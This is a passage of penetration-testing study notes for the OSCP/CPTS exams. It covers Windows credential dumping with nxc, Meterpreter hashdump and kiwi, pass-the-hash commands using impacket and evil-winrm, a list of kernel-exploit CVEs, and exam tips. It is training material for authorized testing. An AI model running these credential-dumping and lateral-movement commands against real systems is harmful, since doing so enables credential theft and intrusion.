nxc smb <target> -u <admin> -p '<pass>' --sam --lsa
```

```
# ── METERPRETER SESSION (SYSTEM) — ⚠️ OSCP: one-use Metasploit ──
hashdump
load kiwi
creds_all
```

### Pass the Hash

```bash
# ── ATTACKER MACHINE ──────────────────────────────────────────
impacket-psexec -hashes :NT_HASH Administrator@<target>     # SYSTEM shell (writes a service — noisy)
impacket-wmiexec -hashes :NT_HASH Administrator@<target>     # runs as the user, quieter
evil-winrm -i <target> -u Administrator -H NT_HASH     # WinRM 5985
nxc smb <subnet>/24 -u Administrator -H NT_HASH --local-auth   # where else does it work?
```

> **Only NT hashes can be passed.** NetNTLMv2 and DCC2 must be cracked. Full workflow (RDP with a hash, Invoke-TheHash, why it fails) → [[0.8 lateral_movement#Pass-the-Hash (PtH)|PtH]].

---

## Public / Kernel Exploits — LAST RESORT

Misconfig privesc abuses software set up poorly. Public exploits abuse a **bug in Windows itself**.

```
1. Enumerate  → systeminfo (build, arch, hotfixes)
2. Analyse    → WES-NG on attacker  /  searchsploit
3. Evaluate   → READ it. Right build? Right arch? Crash risk?
4. Transfer   → [[file_transfers]]
5. Execute    → run it
6. Verify     → whoami → nt authority\system
```

|Name|Identifier|Affects|
|---|---|---|
|**HiveNightmare / SeriousSAM**|CVE-2021-36934|Win10/11 builds where users can read SAM via shadow copies|
|**PrintNightmare**|CVE-2021-1675 / CVE-2021-34527|Print Spooler — unpatched hosts|
|**MS16-032**|CVE-2016-0099|Secondary Logon — Win7/8/2008/2012|
|**MS16-135**|CVE-2016-7255|Win32k — Win7–10 / Server 2008–2016|
|**EternalBlue**|MS17-010|SMBv1 — remote, lands as SYSTEM (initial access more than privesc)|

> **Kernel exploits are build- and architecture-specific** — the wrong one can bluescreen the box. Exhaust Potatoes, services, AlwaysInstallElevated, tasks and creds first.

---

## Exam Tips (CPTS / OSCP)

- **`whoami /priv` first, always.** Enabled `SeImpersonate` → PrintSpoofer/GodPotato → SYSTEM in two minutes.
- **`cmdkey /list` and PSReadLine history are free wins.** Check them before any tooling.
- **AlwaysInstallElevated needs BOTH keys.**
- **Unquoted paths need two things:** a writable earlier directory **and** a way to restart the service.
- **Service payloads: `-f exe-service`.** Plain `-f exe` dies with error 1053.
- **`sc.exe`, not `sc`, in PowerShell.**
- **Adding yourself to Administrators needs a new logon** before it takes effect.
- **Pass-the-hash beats cracking** — but only for NT hashes.
- **OSCP: Metasploit is one machine only.** `getsystem`, `hashdump`, `local_exploit_suggester` all count. PowerUp's abuse functions = automated exploitation — do it by hand.
- **CPTS: tools are fine, understanding is graded.** Your report must explain _why_ the vector worked and how to fix it.
- **Report-ready:** screenshot `whoami` + `hostname` + `ipconfig` + the proof file in one frame, and keep every command you ran.
- **Kernel exploits last** — they can BSOD the target.